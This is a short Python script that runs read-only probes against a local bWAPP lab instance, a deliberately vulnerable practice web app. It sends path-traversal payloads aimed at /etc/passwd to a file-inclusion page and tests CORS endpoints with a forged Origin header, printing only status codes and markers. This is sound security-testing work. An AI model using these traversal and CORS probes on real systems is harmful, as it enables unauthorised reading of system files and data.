"""Manual read-only probes for the 2026-11-12 bWAPP mapping gaps.

Prints only status codes, bytes, header names and whether the passwd marker is
present; the session cookie value is never printed.
"""
from __future__ import annotations

import urllib.parse
import urllib.request

from app import sessions
from app.scheduler import resolve_project

BASE = "http://127.0.0.1:8081"


def main() -> int:
    project = resolve_project("bwapp-r4")
    cookie = sessions.jar_for(project, "login", "127.0.0.1:8081") or ""

    def get(url: str, extra: str = "", origin: str = ""):
        headers = {"Cookie": cookie + (f"; {extra}" if extra else "")}
        if origin:
            headers["Origin"] = origin
        request = urllib.request.Request(url, headers=headers)
        try:
            with urllib.request.urlopen(request, timeout=10) as response:
                return (response.status,
                        response.read().decode("utf-8", "replace"),
                        dict(response.headers))
        except Exception as exc:                       # noqa: BLE001 - probe
            return None, str(exc), {}

    for depth in (4, 6, 8):
        payload = "../" * depth + "etc/passwd"
        code, body, _ = get(BASE + "/rlfi.php?language=" + urllib.parse.quote(payload))
        print(f"rlfi depth={depth} status={code} passwd={'root:x:0:0' in body}")

    for path in ("/sm_cors.php", "/secret-cors-1.php"):
        code, body, headers = get(BASE + path)
        print(f"{path} status={code} acao={headers.get('Access-Control-Allow-Origin')!r} "
              f"bytes={len(body)}")

    code, body, headers = get(BASE + "/secret-cors-2.php", "security_level=1",
                              "intranet.itsecgames.com")
    print(f"/secret-cors-2.php level=1 origin=intranet status={code} "
          f"acao={headers.get('Access-Control-Allow-Origin')!r} bytes={len(body)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
